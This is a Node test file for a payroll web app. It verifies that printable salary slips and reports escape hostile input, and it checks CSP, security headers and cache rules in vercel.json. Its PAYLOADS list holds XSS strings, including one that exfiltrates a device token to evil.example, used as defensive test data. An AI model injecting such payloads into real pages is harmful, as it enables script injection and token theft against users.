// Security and PWA hardening tests. Run with: npm test
import { test } from 'node:test';
import assert from 'node:assert/strict';
import { createHash } from 'node:crypto';
import { readFileSync } from 'node:fs';
import {
  generateSalarySlipHtml,
  generateSiteReportHtml,
  generateMonthlyPayrollHtml,
  PRINT_TOOLBAR_SCRIPT,
  PRINT_TOOLBAR_SCRIPT_HASH,
  PRINTABLE_DOCUMENT_CSP,
} from './printableDocument.js';
import { escapeHtml } from './html.js';
import { AUTO_RELOAD_COOLDOWN_MS, claimAutomaticReload, isChunkLoadError } from './chunkRecovery.js';

const vercelConfig = JSON.parse(readFileSync(new URL('../../../vercel.json', import.meta.url), 'utf8'));

const PAYLOADS = [
  '<img src=x onerror="localStorage.setItem(\'pwned\',1)">',
  '"><script>alert(document.domain)</script>',
  "</title><script>fetch('//evil.example/'+localStorage.attendly_device_token)</script>",
  "' onmouseover='alert(1)",
  '<svg/onload=alert(1)>',
];

const tagsOf = (html) => html.match(/<[a-zA-Z][^>]*>/g) || [];

const assertNoInjectedMarkup = (html, label) => {
  const scripts = html.match(/<script\b[^>]*>[\s\S]*?<\/script>/gi) || [];
  assert.equal(scripts.length, 1, `${label}: exactly one script (the toolbar)`);
  assert.equal(scripts[0], `<script>${PRINT_TOOLBAR_SCRIPT}</script>`, `${label}: only the pinned toolbar script`);
  for (const tag of tagsOf(html)) {
    assert.doesNotMatch(tag, /\son[a-z]+\s*=/i, `${label}: no inline event handler in ${tag}`);
    assert.doesNotMatch(tag, /^<(img|svg|iframe|object|embed)\b/i, `${label}: no injected element ${tag}`);
  }
  assert.match(html, /<meta http-equiv="Content-Security-Policy" content="[^"]*connect-src|default-src 'none'/);
  assert.ok(html.includes(PRINTABLE_DOCUMENT_CSP), `${label}: document CSP present`);
};

test('escapeHtml escapes all HTML-significant characters', () => {
  assert.equal(escapeHtml(`<a href="x">'&'</a>`), '&lt;a href=&quot;x&quot;&gt;&#39;&amp;&#39;&lt;/a&gt;');
  assert.equal(escapeHtml(null), '');
  assert.equal(escapeHtml(42), '42');
});

test('printable salary slip: hostile worker, site and month values are inert text', () => {
  for (const p of PAYLOADS) {
    const html = generateSalarySlipHtml({
      worker: { worker_name: p, daily_wage: '700', total_work_units: '3', gross_earnings: '2100', total_advances: '0', net_payable: '2100' },
      sitesWorked: [{ site_id: 1, site_name: p, work_units: '3', earnings: '2100' }],
      monthName: p,
      year: p,
    });
    assertNoInjectedMarkup(html, 'salary slip');
    assert.ok(html.includes(escapeHtml(p)), 'payload is shown as escaped text');
  }
});

test('printable site report and monthly payroll: hostile names are inert text', () => {
  for (const p of PAYLOADS) {
    const site = { site_name: p, unique_worker_count: p, total_work_units: '2', total_labour_expense: '1400',
      workers: [{ worker_name: p, work_units: '2', daily_wage: '700', labour_cost: '1400' }] };
    assertNoInjectedMarkup(generateSiteReportHtml({ site, monthName: p, year: 2026 }), 'site report');
    const payrollData = { totals: { total_workers: p, total_work_units: '2', total_advances: '0', total_net_payable: '1400' },
      worker_summaries: [{ worker_name: p, daily_wage: '700', total_work_units: '2', gross_earnings: '1400', total_advances: '0', net_payable: '1400' }] };
    assertNoInjectedMarkup(generateMonthlyPayrollHtml({ payrollData, monthName: p, year: 2026 }), 'monthly payroll');
  }
});

test('printable documents keep their toolbar actions without inline handlers', () => {
  const html = generateMonthlyPayrollHtml({ payrollData: {}, monthName: 'October', year: 2026 });
  for (const action of ['print', 'share', 'close']) assert.match(html, new RegExp(`data-action="${action}"`));
  assert.doesNotMatch(html, /onclick=/i);
});

test('the toolbar script hash is correct and allowed by both the document CSP and vercel.json', () => {
  const hash = `sha256-${createHash('sha256').update(PRINT_TOOLBAR_SCRIPT, 'utf8').digest('base64')}`;
  assert.equal(hash, PRINT_TOOLBAR_SCRIPT_HASH);
  assert.ok(PRINTABLE_DOCUMENT_CSP.includes(`script-src '${hash}'`));
  assert.ok(PRINTABLE_DOCUMENT_CSP.includes("default-src 'none'"), 'printable documents get no network access');
  const csp = headerValue('/login', 'Content-Security-Policy');
  assert.ok(csp.includes(`'${hash}'`), 'blob documents inherit the app CSP, which must allow the toolbar script');
});

// --- vercel.json ---
const toRegExp = (source) => new RegExp(`^${source.replace(/\(\.\*\)/g, '.*')}$`);
const headersFor = (path) => vercelConfig.headers.filter((rule) => toRegExp(rule.source).test(path)).flatMap((rule) => rule.headers);
const headerValue = (path, key) => {
  const matches = headersFor(path).filter((h) => h.key.toLowerCase() === key.toLowerCase());
  return matches.length ? matches[matches.length - 1].value : undefined;
};

test('vercel.json: fingerprinted assets are immutable for a year; index.html and sw.js are never long-cached', () => {
  assert.equal(headerValue('/assets/index-Ab12Cd34.js', 'Cache-Control'), 'public, max-age=31536000, immutable');
  assert.equal(headerValue('/assets/Payroll-x9.css', 'Cache-Control'), 'public, max-age=31536000, immutable');
  assert.equal(headerValue('/sw.js', 'Cache-Control'), 'no-cache');
  for (const path of ['/', '/index.html', '/login', '/payroll', '/manifest.json', '/api/workers']) {
    const cc = headerValue(path, 'Cache-Control');
    assert.ok(!cc || !/max-age=[1-9]|immutable/.test(cc), `${path} must not be long-cached (got ${cc})`);
  }
});

test('vercel.json: security headers on every route, strict CSP', () => {
  for (const path of ['/', '/login', '/assets/index-x.js', '/api/workers', '/sw.js']) {
    assert.equal(headerValue(path, 'X-Content-Type-Options'), 'nosniff');
    assert.equal(headerValue(path, 'X-Frame-Options'), 'DENY');
    assert.ok(headerValue(path, 'Referrer-Policy'));
    assert.ok(headerValue(path, 'Permissions-Policy'));
    assert.ok(headerValue(path, 'Content-Security-Policy'));
  }
  const csp = headerValue('/login', 'Content-Security-Policy');
  const scriptSrc = csp.split(';').map((d) => d.trim()).find((d) => d.startsWith('script-src'));
  assert.doesNotMatch(scriptSrc, /unsafe-inline|unsafe-eval|\*/);
  for (const directive of ["frame-ancestors 'none'", "object-src 'none'", "connect-src 'self'", "base-uri 'self'", "worker-src 'self'"]) {
    assert.ok(csp.includes(directive), directive);
  }
});

// --- chunk recovery ---
const memoryStorage = () => {
  const data = new Map();
  return { getItem: (k) => (data.has(k) ? data.get(k) : null), setItem: (k, v) => data.set(k, String(v)) };
};

test('automatic reload after a failed page download happens at most once per cooldown (no loops)', () => {
  const storage = memoryStorage();
  assert.equal(claimAutomaticReload(storage, 1_000_000), true);
  assert.equal(claimAutomaticReload(storage, 1_000_000 + 1), false);
  assert.equal(claimAutomaticReload(storage, 1_000_000 + AUTO_RELOAD_COOLDOWN_MS - 1), false);
  assert.equal(claimAutomaticReload(storage, 1_000_000 + AUTO_RELOAD_COOLDOWN_MS), true);
  const broken = { getItem: () => { throw new Error('denied'); }, setItem: () => { throw new Error('denied'); } };
  assert.equal(claimAutomaticReload(broken, 5), false, 'no storage -> never auto-reload');
});

test('chunk-load errors from Chrome, Safari and Firefox are recognised; other errors are not', () => {
  assert.ok(isChunkLoadError(new TypeError('Failed to fetch dynamically imported module: https://x/assets/Payroll-1.js')));
  assert.ok(isChunkLoadError(new TypeError('Importing a module script failed.')));
  assert.ok(isChunkLoadError(new TypeError('error loading dynamically imported module')));
  assert.ok(!isChunkLoadError(new TypeError("Cannot read properties of undefined (reading 'map')")));
});

test('vercel.json: SPA rewrites cover Materials nested routes and Analytics before catch-all while preserving API routing', () => {
  const sources = vercelConfig.rewrites.map((r) => r.source);
  const catchAllIdx = sources.indexOf('/(.*)');
  assert.ok(catchAllIdx > 0);
  for (const required of ['/api', '/api/:path*', '/analytics', '/materials/:path*', '/materials']) {
    const idx = sources.indexOf(required);
    assert.ok(idx >= 0 && idx < catchAllIdx, `${required} must precede catch-all rewrite`);
  }
  const materialsWildcard = vercelConfig.rewrites.find((r) => r.source === '/materials/:path*');
  const materialsRoot = vercelConfig.rewrites.find((r) => r.source === '/materials');
  assert.equal(materialsWildcard.destination, '/index.html');
  assert.equal(materialsRoot.destination, '/index.html');
  for (const nested of ['/materials', '/materials/report', '/materials/vendors/1', '/materials/purchases/1', '/analytics']) {
    assert.ok(headerValue(nested, 'Content-Security-Policy'));
    assert.equal(headerValue(nested, 'X-Frame-Options'), 'DENY');
  }
});

test('printable site report shows each worker labour cost (labour_expense) and it reconciles with the site total', () => {
  const site = { site_name: 'Andheri', unique_worker_count: 2, total_work_units: '3.5', total_labour_expense: '2450.00',
    workers: [
      { worker_name: 'Ravi', work_units: '2.0', daily_wage: '700.00', labour_expense: '1400.00' },
      { worker_name: 'Amit', work_units: '1.5', daily_wage: '700.00', labour_expense: '1050.00' },
    ] };
  const html = generateSiteReportHtml({ site, monthName: 'October', year: 2026 });
  const rows = [...html.matchAll(/<td class="num" style="font-weight: 700;">₹([\d,]+)<\/td>/g)].map((m) => Number(m[1].replace(/,/g, '')));
  assert.deepEqual(rows, [1400, 1050]);
  assert.equal(rows.reduce((a, b) => a + b, 0), Number(site.total_labour_expense));
});
